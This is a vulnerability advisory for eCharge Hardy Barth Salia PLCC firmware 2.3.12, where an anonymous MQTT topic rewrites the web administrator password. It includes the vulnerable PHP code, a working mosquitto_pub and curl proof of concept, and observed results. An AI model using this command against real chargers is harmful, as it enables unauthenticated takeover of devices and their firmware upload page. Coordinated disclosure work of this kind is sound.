# [CVE-TBD] eCharge Hardy Barth Salia PLCC 2.3.12 Missing Authentication for Critical Function

## VulDB Submission Fields

- Vendor: eCharge Hardy Barth
- Product: Salia PLCC
- Version or Commit: 2.3.12
- Vulnerability: Missing Authentication for Critical Function (CWE-306)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/echarge-salia-plcc/03-mqtt-changeuserpass-missing-authentication
- Description:

```
A missing authentication vulnerability was discovered in eCharge Hardy Barth Salia PLCC firmware v2.3.12. The MQTT control daemon /srv/salia/mqtt.php handles the topic port0/salia/changeuserpass and rewrites the web administrator entry in /etc/htpasswd/.htpasswd with a crypt hash of the supplied payload. The firmware's Mosquitto broker is configured with allow_anonymous true on TCP 1883 and on WebSocket 9001 (proxied without authentication at /mqtt), and no authorization check is performed for this topic, so an unauthenticated network attacker can set the administrator password to a value of their choice. Reproduction: mosquitto_pub -h <host> -p 1883 -t port0/salia/changeuserpass -m 'attacker2026x' rewrites the user line in /etc/htpasswd/.htpasswd, after which curl -u user:attacker2026x http://<host>/config.php returns HTTP 200 instead of HTTP 401. The attacker thereby gains authenticated access to the configuration and firmware pages, including the unrestricted firmware upload handler. Proposed CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N (9.1).
```

---

## Technical Disclosure

### Summary

The Salia PLCC web UI is protected by HTTP Basic authentication against `/etc/htpasswd/.htpasswd`. The MQTT control daemon exposes a credential-change operation on a topic that any anonymous MQTT client can publish to. A single publish replaces the `user` entry with a hash of the attacker's password, giving the attacker administrator access to the protected web interface.

### Affected Product and Firmware

- Vendor: eCharge Hardy Barth GmbH
- Product: Salia PLCC (I2SE Tarragon platform)
- Firmware: 2.3.12, build `2.3_pre12_20241218` (2024-12-18)
- Components: Mosquitto 2.0.18, `/srv/salia/mqtt.php`, lighttpd 1.4.67 Basic auth

### Vulnerability Details and Root Cause

`/srv/salia/mqtt.php`:

```php
if ($topic=="port0/salia/changeuserpass") {
    if (trim($msg)<>"") {
        $pass = crypt(trim($msg), "eCharge");
        $ht = file_get_contents('/etc/htpasswd/.htpasswd');
        $ar = explode("\n", $ht);
        foreach ($ar as $line) {
            $p = strpos($line, ":");
            $usr = substr($line,0,$p);
            if ($usr=="user") $data .= $usr.":".$pass."\n";
            else $data .= $line."\n";
        }
        file_put_contents('/etc/htpasswd/.htpasswd', $data);
    }
    return;
}
```

The handler performs no authentication or authorization. The broker accepts anonymous clients:

```
listener 1883
listener 9001
protocol websockets
allow_anonymous true
```

and lighttpd proxies `/mqtt` to 9001 without an `auth.require` entry. `mqtt.php` runs as root from `/etc/rc.local` via `/srv/salia/start.sh`, so the rewrite of the root-owned htpasswd file succeeds.

The same code path exists for the `service` account (`port0/salia/changeservicepass`).

### Vulnerable Component / Function / Call Chain

```
anonymous MQTT publish (TCP 1883 / WS 9001 / HTTP /mqtt)
  -> Mosquitto (allow_anonymous true)
  -> mqtt.php -> mqtt_salia("port0/salia/changeuserpass", payload)
  -> crypt(payload) -> file_put_contents('/etc/htpasswd/.htpasswd')
  -> lighttpd Basic auth accepts user:<payload>
  -> authenticated /config.php, /firmware.php, ...
```

### Authentication Requirements and Attack Conditions

- No credentials are required for the MQTT publish.
- The attacker must reach TCP 1883/9001 or HTTP(S) port 80/443 (WebSocket `/mqtt`).
- No user interaction and no existing session are needed.

### Proof of Concept and Reproduction

```bash
mosquitto_pub -h <host> -p 1883 \
  -t 'port0/salia/changeuserpass' \
  -m 'attacker2026x'

curl -s -o /dev/null -w '%{http_code}\n' \
  -u user:attacker2026x http://<host>/config.php
# 200
```

Before the publish the same request returns `401`.

### Observed Results and Evidence

In an isolated rehost of the 2.3.12 rootfs with the firmware's own Mosquitto and `mqtt.php`:

```
before: user:eCe3dIDOdTJEQ
after:  user:eCoWuTuIp1ixI

GET /config.php (user:attacker2026x) -> HTTP 200
GET /          (user:attacker2026x) -> HTTP 200
GET /config.php (no credentials)     -> HTTP 401
```

The `service` and `system` entries were left unchanged, confirming the targeted rewrite of the `user` account.

### Security Impact

- Pre-authentication administrator account takeover of the web management interface.
- Access to configuration, charging logs, RFID management and the firmware upload page.
- Combined with the unrestricted upload in `/firmware.php` and the configuration handler, this enables persistent device manipulation.
- The same primitive exists for the `service` account.

### CWE and CVSS Vector

- CWE-306: Missing Authentication for Critical Function
- CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` (9.1)

### Related CVEs / Novelty Analysis

- CVE-2025-10371 covers a file write via `/api.php` `setrfidlist`; this issue is a credential-management operation in `mqtt.php` with a different sink (`/etc/htpasswd/.htpasswd`) and a different impact (account takeover).
- CVE-2025-5873 covers the upload handler itself; this issue bypasses the authentication that protects it.
- CVE-2025-48417 covers a hard-coded TLS key.
- No public CVE covers `port0/salia/changeuserpass` or password reset through the MQTT control plane. The fix for a shell-escaping issue in the firmware-update handler would not fix this issue, and vice versa.

### Suggested Remediation

- Require authentication and authorization for all MQTT control topics; remove `allow_anonymous true` and restrict the `/mqtt` proxy.
- Move credential changes to an authenticated administrative interface and require the current password.
- Run `mqtt.php` with the least privilege required instead of root.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
